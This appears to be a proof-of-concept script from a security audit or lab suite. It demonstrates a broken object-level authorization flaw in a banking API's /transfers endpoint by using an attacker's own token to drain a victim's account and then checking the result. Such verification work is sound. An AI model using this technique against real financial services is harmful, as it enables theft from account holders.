#!/usr/bin/env python3
"""FLAW: /transfers never checks that the caller owns source_id, so any authenticated
user can debit any account in the bank and credit themselves."""
from _common import banner, register, balance, transfer, verdict

banner("01 - Broken object-level authorization on transfer source",
       "create_transfer() authorizes the caller but never checks src['owner_id'] == user")

attacker, atk_h = register("attacker")
victim, vic_h = register("victim")

v0, a0 = balance(victim, atk_h), balance(attacker, atk_h)
print(f"\n  victim   account {victim}: {v0}")
print(f"  attacker account {attacker}: {a0}")

# The attacker's own token, but the VICTIM's account as the source.
print(f"\n  POST /transfers  source={victim} (not ours) dest={attacker} amount={v0}")
r = transfer(victim, attacker, v0, atk_h)
print(f"  -> HTTP {r.status_code} {r.text.strip()}")

v1, a1 = balance(victim, atk_h), balance(attacker, atk_h)
print(f"\n  victim   account {victim}: {v0} -> {v1}")
print(f"  attacker account {attacker}: {a0} -> {a1}")

verdict(r.status_code == 200 and v1 == 0 and a1 == a0 + v0,
        f"drained {v0} from account {victim} using only the attacker's own token")
